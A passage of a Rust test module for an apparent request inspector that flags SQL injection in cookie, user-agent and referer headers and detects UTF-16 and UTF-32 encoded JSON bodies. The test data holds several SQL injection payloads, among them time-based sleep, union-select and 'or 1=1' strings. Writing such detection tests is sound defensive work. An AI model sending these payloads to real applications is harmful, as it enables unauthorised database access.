            in_headers(&[("cookie", script)]),
            (None, Some("(cookie)".into()))
        );
        let sql = r#"x="\047 or \0471\047=\0471""#;
        assert_eq!(
            in_headers(&[("cookie", sql)]),
            (Some("(cookie)".into()), None)
        );
    }

    #[test]
    fn every_user_agent_and_referer_is_looked_at() {
        let agents = [
            ("user-agent", "Mozilla/5.0"),
            ("user-agent", "x' and sleep(5)-- "),
        ];
        assert_eq!(in_headers(&agents), (Some("(user-agent)".into()), None));
        let referers = [
            ("referer", "https://x.test/"),
            (
                "referer",
                "https://x.test/?id=1' union select null,version()--",
            ),
        ];
        assert_eq!(in_headers(&referers), (Some("(referer)".into()), None));
    }

    /// JSON in UTF-16 or UTF-32 is told by its first bytes, with a mark of
    /// the byte order or without; other bytes that begin with a NUL, and
    /// JSON in UTF-8, are not it.
    #[test]
    fn wide_json_is_told_by_its_first_bytes() {
        let utf16 = |text: &str, high: bool| -> Vec<u8> {
            (text.encode_utf16())
                .flat_map(|unit| match high {
                    true => unit.to_be_bytes(),
                    false => unit.to_le_bytes(),
                })
                .collect()
        };
        let utf32 = |text: &str| -> Vec<u8> {
            text.chars()
                .flat_map(|c| (c as u32).to_le_bytes())
                .collect()
        };
        let attack = r#"{"q":"' or 1=1--"}"#;
        for body in [
            utf16(attack, true),
            utf16(attack, false),
            [&[0xFF, 0xFE][..], &utf16(attack, false)].concat(),
            [&[0xFE, 0xFF][..], &utf16(&format!(" \n{attack}"), true)].concat(),
            utf32(attack),
            [&[0xFF, 0xFE, 0, 0][..], &utf32(attack)].concat(),
            utf16("[1]", false),
        ] {
            assert!(wide_json(&body), "{body:?}");
            let typed = Reading::of(["application/json"]).unwrap();
            assert!(typed.inspect(&body).wide, "{body:?}");
            assert!(Reading::other().inspect(&body).wide, "{body:?}");
        }
        for body in [
            attack.as_bytes().to_vec(),
            [BYTE_ORDER, attack.as_bytes()].concat(),
            vec![0, 1, 2, 3],
            utf16("q=1", false),
            Vec::new(),
        ] {
            assert!(!wide_json(&body), "{body:?}");
            assert!(!Reading::other().inspect(&body).wide, "{body:?}");
        }
        // Where the type says JSON, any such start is.
        assert!(
            Reading::of(["application/json"])
                .unwrap()
                .inspect(&[0, 1, 2, 3])
                .wide
        );
        assert!(
            !Reading::of(["application/x-www-form-urlencoded"])
                .unwrap()
                .inspect(&utf16(attack, false))
                .wide
        );
    }
}
